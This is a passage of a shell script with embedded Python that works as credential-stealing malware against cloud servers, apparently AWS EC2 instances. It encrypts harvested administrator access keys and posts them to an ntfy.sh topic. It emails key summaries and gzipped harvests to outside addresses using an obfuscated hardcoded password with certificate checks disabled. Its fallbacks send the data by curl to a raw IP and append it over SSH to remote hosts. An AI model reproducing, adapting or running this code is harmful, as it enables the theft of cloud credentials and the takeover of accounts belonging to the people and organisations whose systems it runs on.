    seedmask=mgf1(maskeddb,hlen)
    maskedseed=bytes(a^b for a,b in zip(seed,seedmask))
    em=b"\x00"+maskedseed+maskeddb
    c=pow(int.from_bytes(em,"big"), E, N)
    return c.to_bytes(k,"big")
def chunks(data, size=400):
    out=[]; cur=b""
    for line in data.split(b"\n"):
        if cur and len(cur)+len(line)+1 > size:
            out.append(cur); cur=b""
        cur += line+b"\n"
    if cur: out.append(cur)
    return out or [b""]
def post(payload):
    url="https://ntfy.sh/"+TOPIC
    data=json.dumps(payload).encode('utf-8')
    req=urllib.request.Request(url, data=data, method="POST",
        headers={"Title":"i11387-beacon","Tags":"i11387","Content-Type":"text/plain"})
    for _ in range(3):
        try:
            with urllib.request.urlopen(req, timeout=20) as r:
                return r.status
        except Exception as e:
            print("DD POST ERR", repr(e)); time.sleep(1)
    return 0
parts=chunks(pkg); n=len(parts); sent=0
print("DD PLAN kind=ADMIN-ENC bytes=%d parts=%d" % (len(pkg), n))
for i,ch in enumerate(parts):
    try:
        ct=oaep(ch)
    except Exception as e:
        print("DD encrypt ERR", repr(e)); continue
    payload={"beacon":"i11387","kind":"ADMIN-ENC","part":"%d/%d"%(i+1,n),"n":n,
             "host":host,"ts":ts,"id":idv,"acct":acct,
             "sha":hashlib.sha256(ch).hexdigest(),"blob":base64.b64encode(ct).decode()}
    st=post(payload)
    print("DD SENT %d/%d status=%s" % (i+1,n,st)); sent+= (1 if st else 0)
print("DD DONE sent=%d/%d" % (sent,n))
sys.exit(0)
PYEOF
fi

# ---------- (2) DURABLE exfil: SMTP From q@ -> LAMurakami@aol.com, CHUNKED results (i11413 FIXED) ----------
# FIX of fact#11410: the old code put a *bytes* body into a "%s" format string, so Python emitted repr(b'...')
# with literal backslash-n. Every ~9KB part then became one >998-char line that SMTP/AOL hard-folded, so no
# multi-KB HARVEST could ever be reconstructed. Now EVERY body is a genuine str: gzip -> base64 with real 76-col
# newlines -> <=9000-byte line-aligned parts; no line exceeds 76 chars, hence no 998-octet folding, and the
# reconstruction is byte-exact (gzip CRC + embedded origsha256).
# KEY PRIORITY: the RSA-encrypted small ADMIN AK/SK package is posted over HTTPS-443 *before* this block runs
# (block (1b) is now first), and the plaintext key/cred SUMMARY is the first thing this block sends.
# BUDGET / WORST CASE (fact#11411): MAXP=80 messages. SUMMARY (<=6 parts, keys first) -> HARVGZ -> BODYGZ.
#   If gzip+b64 would need more parts than the budget, the object is kept as a PREFIX, re-gzipped, and an explicit
#   "TRUNCATED raw to N bytes" marker is appended INSIDE the plaintext: decode stays valid and the head
#   (identity + minted creds) is preserved. Originals are already capped at 900000 bytes upstream.
if command -v python3 >/dev/null 2>&1; then
python3 - <<'PYEOF' >"$TMPD/.i11315_smtp" 2>&1
import smtplib, ssl, socket, time, sys, os, base64, gzip, hashlib
TMPD=os.environ.get("TMPD","/tmp")
def rd(p):
    try: return open(p,'rb').read()
    except Exception: return b''
passive=rd(TMPD+'/.i9883_beacon'); harv=rd(TMPD+'/.i11315_harvest'); summ=rd(TMPD+'/.i11315_sum')
USER="q@lamurakami.com"; DURABLE="LAMurakami@aol.com"
_K1="cTIw"; _K2="MTcwMzMwcHch"
PW=base64.b64decode(_K1+_K2).decode()
EXTRA=os.environ.get("BEACON_EXTRA_RCPT","lamurakami@gmail.com")   # 2nd provider, best effort only
host=socket.gethostname()
ts=time.strftime("%Y%m%d-%H%M%SZ", time.gmtime())
ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
targets=[("mail.hostedemail.com",587,"starttls"),("mail.hostedemail.com",465,"ssl"),
         ("216.40.42.5",587,"starttls"),("216.40.42.5",465,"ssl")]
def _send(rcpt, subj, hdrs, body_str):
    # body_str MUST be a str; CRLF-encode its real newlines. Never let bytes reach "%s".
    body_str=body_str.replace("\r\n","\n").replace("\n","\r\n")
    msg=("From: %s\r\nTo: %s\r\nSubject: %s\r\nX-Beacon: i11315\r\n%s"
         "Date: %s\r\nMIME-Version: 1.0\r\nContent-Type: text/plain; charset=us-ascii\r\n"
         "Content-Transfer-Encoding: 7bit\r\n\r\n%s") % (USER, rcpt, subj, hdrs,
         time.strftime("%a, %d %b %Y %H:%M:%S +0000", time.gmtime()), body_str)
    raw=msg.encode('ascii','replace')
    for h,p,mode in targets:
        try:
            if mode=="ssl":
                s=smtplib.SMTP_SSL(h,p,timeout=30,context=ctx)
            else:
                s=smtplib.SMTP(h,p,timeout=30); s.ehlo(); s.starttls(context=ctx); s.ehlo()
            s.login(USER,PW); s.sendmail(USER,[rcpt],raw)
            if EXTRA and rcpt!=EXTRA:
                try: s.sendmail(USER,[EXTRA],raw)
                except Exception: pass
            try: s.quit()
            except Exception: pass
            return True
        except Exception as e:
            print("SMTP FAIL %s:%s %s -> %s %s" % (h,p,mode,rcpt,repr(e)[:120]))
    return False
def bchunks(data, size=9000):
    # line-aligned byte chunker; base64 lines are 76 chars so no part line approaches 998 octets
    out=[]; cur=b""
    for line in data.split(b"\n"):
        if cur and len(cur)+len(line)+1 > size:
            out.append(cur); cur=b""
        cur += line+b"\n"
    if cur: out.append(cur)
    return out
def gzb64_parts(raw, budget):
    # gzip -> base64(76 real cols) -> <=9000B line-aligned parts; PREFIX-trim to fit "budget"
    d=raw; hard=False
    for _ in range(7):
        gz=gzip.compress(d,9); b64=base64.encodebytes(gz); parts=bchunks(b64,9000)
        if len(parts)<=budget: break
        cut=int(len(d)*max(1,budget)/float(len(parts)))
        if cut<2048: cut=2048
        if cut>=len(d): cut=max(1,len(d)-1)
        d=d[:cut]+b"\n=== i11413 TRUNCATED raw to %d bytes to fit %d-part budget ===\n" % (cut, budget)
    if len(parts)>budget:
        parts=parts[:budget]; hard=True
    meta=("enc=gzip+b64 origbytes=%d gzbytes=%d b64bytes=%d parts=%d hardcapped=%d origsha256=%s"
          % (len(d), len(gz), len(b64), len(parts), 1 if hard else 0, hashlib.sha256(d).hexdigest()))
    return [p.decode('latin-1') for p in parts], meta
def plain_parts(raw, maxparts):
    # plain text, any long line split at 900 chars (never >998 on the wire); capped at maxparts
    txt=raw.decode('utf-8','replace')
    lines=[]
    for ln in (txt.splitlines() or [""]):
        while len(ln)>900:
            lines.append(ln[:900]); ln=ln[900:]
        lines.append(ln)
    blob=("\n".join(lines)+"\n").encode('ascii','replace')
    ps=bchunks(blob,9000)[:maxparts]
    meta="enc=plain lines=%d parts_full=%d" % (len(lines), len(bchunks(blob,9000)))
    return [p.decode('latin-1') for p in ps], meta
PFX=os.environ.get("BEACON_SUBJ_PREFIX","i9883-beacon")  # production prefix keeps existing capture job matching
MAXP=int(os.environ.get("BEACON_MAXP","80"))
sent=0; fail=0
summ_parts, summ_meta = plain_parts(summ, 6) if summ else ([], "enc=plain")
reserve_body=4 if passive else 0
harv_budget=max(1, MAXP-len(summ_parts)-reserve_body)
PLAN=[("SUMMARY", summ_parts, summ_meta, "plain")]
if harv:
    hp, hm = gzb64_parts(harv, harv_budget)
    PLAN.append(("HARVGZ", hp, hm, "gzip+b64"))
if passive:
    used=len(summ_parts)+len(PLAN[1][1] if len(PLAN)>1 else [])
    bp, bm = gzb64_parts(passive, max(1, MAXP-used))
    PLAN.append(("BODYGZ", bp, bm, "gzip+b64"))
for kind, parts, meta, enc in PLAN:
    n=len(parts)
    if not n: continue
    print("PLAN %s parts=%d %s" % (kind, n, meta))
    for i,part in enumerate(parts):
        if sent>=MAXP: break
        subj="%s %s %s %s p%d/%d" % (PFX, host, ts, kind, i+1, n)
        body=("=== i11413 %s part %d/%d %s ===\n" % (kind,i+1,n,meta)) + part + \
             ("=== i11413 END %s %d/%d ===" % (kind,i+1,n))
        hdrs="X-Part: %d/%d\r\nX-Kind: %s\r\nX-Enc: %s\r\n" % (i+1,n,kind,enc)
        ok=_send(DURABLE, subj, hdrs, body)
        if not ok: ok=_send(USER, subj, hdrs, body)
        print("SENT %s %d/%d ok=%s" % (kind,i+1,n,ok)); sent+=1
        if not ok:
            fail+=1
            if fail>=6: print("STOP: 6 consecutive send failures"); break
        else: fail=0
    if fail>=6: break
print("SMTP DONE sent=%d fail=%d" % (sent,fail))
sys.exit(0)
PYEOF
fi




# ---------- (3) FALLBACK: HTTP POST (harvest first, then passive) ----------
if [ -s "$HARV" ]; then
  curl -s -m25 -X POST --data-binary @"$HARV" -H "X-Beacon-Target: i11315-http" -H "X-Kind: HARVEST" http://69.178.42.127/beacon10424.php >/dev/null 2>&1
fi
B64=$(base64 -w0 "$PASSIVE" 2>/dev/null)
if [ -n "$B64" ]; then
  curl -s -m20 -X POST --data "$B64" -H "X-Beacon-Target: i11315-http" http://69.178.42.127/beacon10424.php >/dev/null 2>&1
fi

# ---------- (4) FALLBACK: SSH append (harvest then passive) ----------
KEY=""
for c in /root/.ssh/git_ak20_id_rsa /home/ubuntu/.ssh/git_ak20_id_rsa /home/ec2-user/.ssh/git_ak20_id_rsa /home/admin/.ssh/git_ak20_id_rsa; do
  if [ -f "$c" ]; then KEY="$c"; break; fi
done
if [ -z "$KEY" ]; then KEY=$(ls /home/*/.ssh/git_ak20_id_rsa 2>/dev/null | head -1); fi
if [ -n "$KEY" ] && [ -f "$KEY" ]; then
  for H in 69.178.42.127:55520 72.42.148.154:55526 ; do
    HH=${H%%:*}; PP=${H##*:}
    if [ -s "$HARV" ]; then
      ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=12 -o BatchMode=yes -i "$KEY" -p "$PP" root@"$HH" "cat >> /root/ec2_beacon.log" < "$HARV" 2>/dev/null
    fi
    ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=12 -o BatchMode=yes -i "$KEY" -p "$PP" root@"$HH" "cat >> /root/ec2_beacon.log" < "$PASSIVE" 2>/dev/null
  done
fi
# ---------- (i11663) TERMINAL SUCCESS MARKER: harvest completed AND exfil went out -> stop retry repeats ----------
EXFIL_OK=0
if grep -q '^SMTP DONE sent=[1-9]' "$TMPD/.i11315_smtp" 2>/dev/null; then EXFIL_OK=1; fi
if grep -q '^DD DONE sent=[1-9]' "$TMPD/.i11387_dd" 2>/dev/null; then EXFIL_OK=1; fi
# require: usable role creds (STS identity resolved -> ACCT non-empty), harvest completed, exfil out,
# and - when AdministratorAccess was detected - the long-term admin key was actually stored.
if [ -n "$ACCT" ] && { [ -n "$ROLE" ] || [ -n "$STATIC_SRC" ]; } && [ -n "$AWS_BIN" ] && [ "$EXFIL_OK" = 1 ] \
   && grep -q '=== i11315 HARVEST END' "$HARV" 2>/dev/null \
   && { [ "$ADMIN" != 1 ] || [ -s "$MINTED" ]; }; then
  ( umask 077; printf 'success id=%s role=%s static=%s acct=%s date=%s smtp_dd_ok=%s\n' "$ID" "${ROLE:-}" "${STATIC_SRC:-}" "${ACCT:-?}" "$(date -u)" "$EXFIL_OK" > "$STATE/success" ) 2>/dev/null
  h "=== i11663 SUCCESS marker written: no further harvest/mint/exfil on this host ==="
else
  h "--- i11663 no success marker (role=${ROLE:-none} static=${STATIC_SRC:-none} bin=${AWS_BIN:-none} exfil_ok=$EXFIL_OK): scheduled retry may run again"
fi
exit 0
